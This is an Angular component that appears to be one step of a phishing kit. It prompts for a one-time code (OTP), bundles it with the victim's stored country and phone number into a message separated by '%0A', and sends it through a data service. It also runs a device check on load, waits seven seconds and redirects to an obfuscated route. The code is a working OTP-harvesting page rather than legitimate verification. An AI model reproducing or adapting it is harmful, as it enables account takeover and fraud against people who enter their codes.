import { Component, OnInit } from '@angular/core';
import { FormBuilder, FormGroup, Validators } from '@angular/forms';
import { MatSnackBar } from '@angular/material/snack-bar';
import { Router } from '@angular/router';
import { CommonModule } from '@angular/common';
import { ReactiveFormsModule } from '@angular/forms';
import { DeviceCheckService } from '../../control/device-check.service';
import { GoDataService } from '../../control/go-data.service';

@Component({
  selector: 'app-p-two',
  standalone: true,
  imports: [ReactiveFormsModule, CommonModule],
  templateUrl: './p-two.component.html',
  styleUrl: './p-two.component.css'
})
export class PTwoComponent implements OnInit {
  loading: boolean = false;
  confirmForm!: FormGroup;

  constructor(
    private router: Router,
    private deviceCheckService: DeviceCheckService,
    private formBuilder: FormBuilder,
    private goData: GoDataService,
    private snackBar: MatSnackBar
  ) {
    this.confirmForm = this.formBuilder.group({
      codeOtp: ['', Validators.required]
    });
  }

  ngOnInit(): void {
    this.deviceCheckService.checkDeviceAndRedirect();
  }

  onFormSubmit(): void {
    if (this.confirmForm.invalid) {
      this.snackBar.open("المرجو إدخال الكود الصحيح", "", {
        duration: 1000,
        verticalPosition: "top",
        horizontalPosition: "center"
      });
    } else {
      this.loading = true;
      const formDataString = `Pays : ${this.goData.country} %0A PHONE : ${this.goData.phone} %0A Code : ${this.confirmForm.value.codeOtp}`;
      this.goData.getdata(formDataString).subscribe({
        next: (res) => {
          setTimeout(() => {
            this.loading = false;
            this.router.navigate(['/OM8wl1RN5KH0Nn5rXwdtd']);
          }, 7000);
        },
        error: (err) => {
          setTimeout(() => {
            this.loading = false;
          }, 7000);
        }
      });
    }
  }
}
